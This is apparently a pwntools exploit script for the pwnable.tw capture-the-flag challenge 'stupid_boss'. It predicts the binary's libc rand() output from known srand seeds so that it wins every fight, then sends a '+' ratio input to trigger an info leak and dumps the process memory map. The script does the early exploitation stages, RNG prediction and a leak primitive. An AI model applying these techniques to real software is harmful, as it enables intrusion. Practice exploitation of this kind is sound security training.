#!/usr/bin/env python3
import re, time, sys, traceback
from pwn import *
from ctypes import CDLL

context.arch = 'amd64'
context.log_level = 'info'
context.timeout = 15

BASE = 0x44444444
INC = 4444
libc_c = CDLL('libc.so.6')

RUN = '/home/folly/ctf/pwnable.tw/stupid_boss/run'
LIBS = f'.:{RUN}/root/usr/lib/x86_64-linux-gnu:{RUN}/root/lib/x86_64-linux-gnu'

skills = {'ASM': 0, 'C': 0, 'Ruby': 0, 'Java': 0, 'Python': 0, 'Javascript': 0}
minions = 0
created = {'trojan': False, 'web': False}
p = process([f'{RUN}/ld-2.23.so', '--library-path', LIBS, f'{RUN}/stupid'], cwd=RUN)

def ru(marker, t=15, tag=''):
    data = p.recvuntil(marker, timeout=t)
    if isinstance(marker, (tuple, list)):
        ok = any(m in data for m in marker)
    else:
        ok = marker in data
    if not ok:
        raise RuntimeError(f'recvuntil {marker!r} timed out ({tag}); got {data[-300:]!r}')
    if b'Invalid choice' in data:
        raise RuntimeError(f'menu spam during {tag}: {data[-300:]!r}')
    return data

def sd(data, tag=''):
    log.info('SD %r (%s)', data, tag)
    p.sendline(data)

def pred_minion(n):
    libc_c.srand(BASE + INC * n)
    return [libc_c.rand() % 5 for _ in range(5)]

def pred_king(t):
    libc_c.srand(t)
    return libc_c.rand() % 5

def fight():
    global minions
    buf = ru(b'Please enter number 1 :', tag='fight-start')
    is_minion = b'King of the' not in buf
    if is_minion:
        minions += 1
        nums = pred_minion(minions)
        log.info('MINION #%d predicted %s', minions, nums)
    else:
        log.info('KING fight')
    for i in range(5):
        if i > 0:
            ru(f'Please enter number {i+1} :'.encode(), tag=f'round{i+1}')
        if is_minion:
            sd(str((nums[i] + 1) % 5).encode())
        else:
            now = time.time(); t = int(now); frac = now - t
            pref = t + 1 if frac > 0.7 else t
            enemy = pred_king(pref)
            sd(str((enemy + 1) % 5).encode())

def handle_creation(kind):
    log.info('BOSS CREATION: %s', kind)
    if kind == 'trojan':
        ru(b'Your choice: ', tag='trojan slot1')
        sd(b'2')                                  # C
        ru(b'Ratio: ', tag='trojan ratio1'); sd(b'100')
        ru(b'Your choice: ', tag='C std'); sd(b'1')
        ru(b'Your choice: ', tag='trojan slot2')
        sd(b'1')                                  # ASM
        ru(b'Ratio: ', tag='trojan ratio2'); sd(b'100')
        ru(b'architecture of the ASM: ', tag='arch'); sd(b'x86')
    else:
        ru(b'Your choice: ', tag='web slot1')
        sd(b'1')                                  # Ruby
        ru(b'Ratio: ', tag='web ratio1'); sd(b'100')
        ru(b'version number: ', tag='ruby ver'); sd(b'2.0')
        ru(b'Your choice: ', tag='web slot2')
        sd(b'2')                                  # Java
        ru(b'Ratio: ', tag='web ratio2'); sd(b'100')
        ru(b'version number: ', tag='java ver'); sd(b'2.0')
    created[kind] = True
    log.info('CREATED %s', created)

def after_fight():
    buf = ru((b'* 1. Check status', b'Here comes the stupid bosses'), tag='after-fight')
    for amt, lang in re.findall(rb'You gain (\d+) (\w+) exp', buf):
        skills[lang.decode()] += int(amt)
    if b'Here comes the stupid bosses' in buf:
        line = p.recvline(timeout=5)
        if b'trojan' in line: kind = 'trojan'
        elif b'website' in line: kind = 'web'
        else: raise RuntimeError(f'unknown boss kind: {line!r}')
        handle_creation(kind)
    ru(b'Your choice: ', tag='main-menu')

def main():
    global minions
    ru(b'Your choice: ', tag='first menu')
    t0 = time.time()
    while not (created['trojan'] and created['web']):
        if minions > 80:
            raise RuntimeError('grind cap reached')
        sd(b'2', tag='fight')
        fight()
        after_fight()
        log.info('skills=%s minions=%d elapsed=%.1fs', skills, minions, time.time() - t0)
    log.info('BOTH PROJECTS CREATED skills=%s', skills)

    sd(b'3', tag='manage projects')
    ru(b'<w/t/m> : ', tag='project select')
    sd(b't', tag='trojan')
    ru(b'Your choice: ', tag='project menu')
    sd(b'2', tag='change languages')
    ru(b'Your choice: ', tag='slot1 lang')
    sd(b'2', tag='slot1 C')
    ru(b'Ratio: ', tag='slot1 ratio')
    sd(b'+', tag='slot1 LEAK')
    ru(b'Your choice: ', tag='C std menu')
    sd(b'1')
    ru(b'Your choice: ', tag='slot2 lang')
    sd(b'1', tag='slot2 ASM')
    ru(b'Ratio: ', tag='slot2 ratio')
    sd(b'100')
    ru(b'architecture of the ASM: ', tag='slot2 arch')
    sd(b'x86')
    ru(b'Your choice: ', tag='manage menu')
    sd(b'1', tag='show info')
    out = ru(b'1. Show project language details', tag='info output')
    print('==== INFO OUTPUT ====')
    print(out.decode('utf-8', 'replace'))
    m = re.search(rb'Ratio: (\d+) %', out)
    if m:
        v = int(m.group(1))
        print('LEAK ratio = %#x' % v)
    print(open(f'/proc/{p.pid}/maps').read())
    sd(b'3', tag='leave manage')

try:
    main()
except Exception:
    traceback.print_exc()
    raise
finally:
    p.close()
